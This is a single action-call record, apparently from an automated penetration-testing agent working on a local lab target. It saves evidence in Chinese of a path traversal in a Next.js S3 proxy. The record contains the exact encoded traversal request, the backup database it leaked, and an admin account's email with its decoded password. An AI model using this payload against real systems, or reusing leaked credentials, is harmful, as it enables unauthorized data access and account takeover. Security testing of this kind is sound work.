# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32995/api/s3/[slug] (Next.js pages/api/s3/[slug].ts, 其固定拼接 http://s3:8333/assets/${lastSegment})。动作: GET /api/s3/..%2fbackups%2fmanapool.db(单层 ..%2f 使拼接后 URL 归一化为 /backups/manapool.db)。观测: HTTP 200, 8192 字节 SQLite 文件, 解析出 users 表 5 条记录, 含 email 与 base64 密码明文等价物, isMaster=1 的 will.rogers@manapool.com / NoENVMxjGK3N3kG (base64 Tm9FTlZNeGpHSzNOM2tH)。控制含义: 该 S3 代理未限制 bucket 与路径, 可越出 assets 读取任意 s3rver bucket 对象; 备份库直接泄露全部账号密码与管理权限标志。","identifier":"save_traversal_db_leak","state_delta":"{\"nodes\":[{\"id\":\"http://127.0.0.1:32995/api/s3\",\"type\":\"service\",\"attributes\":{\"tech\":\"Next.js API proxy to s3rver:8333\"}},{\"id\":\"vuln:/api/s3 path traversal\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"Path Traversal\",\"impact\":\"read arbitrary bucket objects\"}},{\"id\":\"artifact:backups/manapool.db\",\"type\":\"artifact\",\"attributes\":{\"content\":\"SQLite users table with base64 passwords, isMaster\"}}],\"edges\":[{\"from\":\"http://127.0.0.1:32995/api/s3\",\"type\":\"has_vulnerability\",\"to\":\"vuln:/api/s3 path traversal\"},{\"from\":\"vuln:/api/s3 path traversal\",\"type\":\"accesses\",\"to\":\"artifact:backups/manapool.db\"}]}","tool_name":"do_http_request"}
```

